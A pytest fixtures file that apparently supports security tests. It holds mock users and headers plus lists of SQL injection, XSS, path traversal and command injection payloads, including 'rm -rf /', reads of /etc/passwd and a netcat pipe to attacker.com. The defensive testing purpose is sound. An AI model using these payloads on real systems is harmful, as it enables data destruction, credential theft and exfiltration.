"""
Security test configuration and fixtures.
"""

import pytest
from unittest.mock import MagicMock


@pytest.fixture
def auth_headers_admin():
    """Mock admin authentication headers."""
    return {
        "Authorization": "Bearer mock-admin-token",
        "Content-Type": "application/json"
    }


@pytest.fixture
def auth_headers_analyst():
    """Mock analyst authentication headers."""
    return {
        "Authorization": "Bearer mock-analyst-token",
        "Content-Type": "application/json"
    }


@pytest.fixture
def mock_admin_user():
    """Mock admin user object."""
    user = MagicMock()
    user.id = 1
    user.username = "admin"
    user.email = "admin@example.com"
    user.role = "admin"
    user.is_admin = True
    user.is_analyst = True
    user.is_active = True
    return user


@pytest.fixture
def mock_analyst_user():
    """Mock analyst user object."""
    user = MagicMock()
    user.id = 2
    user.username = "analyst"
    user.email = "analyst@example.com"
    user.role = "analyst"
    user.is_admin = False
    user.is_analyst = True
    user.is_active = True
    return user


@pytest.fixture
def security_test_data():
    """Common security test data."""
    return {
        "sql_injection_payloads": [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "1; DELETE FROM scan_jobs; --",
            "' UNION SELECT * FROM users --",
            "admin'--",
            "' OR 1=1 --",
        ],
        "xss_payloads": [
            "<script>alert('xss')</script>",
            "javascript:alert('xss')",
            "<img src=x onerror=alert('xss')>",
            "<iframe src='javascript:alert(1)'></iframe>",
            "<svg onload=alert('xss')>",
        ],
        "path_traversal_payloads": [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
        ],
        "command_injection_payloads": [
            "test; rm -rf /",
            "test && cat /etc/passwd",
            "test | nc attacker.com 4444",
            "test `whoami`",
            "test $(id)",
        ]
    }


# Security test markers
def pytest_configure(config):
    """Configure pytest markers for security tests."""
    config.addinivalue_line(
        "markers", "security: mark test as a security test"
    )
    config.addinivalue_line(
        "markers", "penetration: mark test as a penetration test"
    )
    config.addinivalue_line(
        "markers", "slow: mark test as slow running"
    )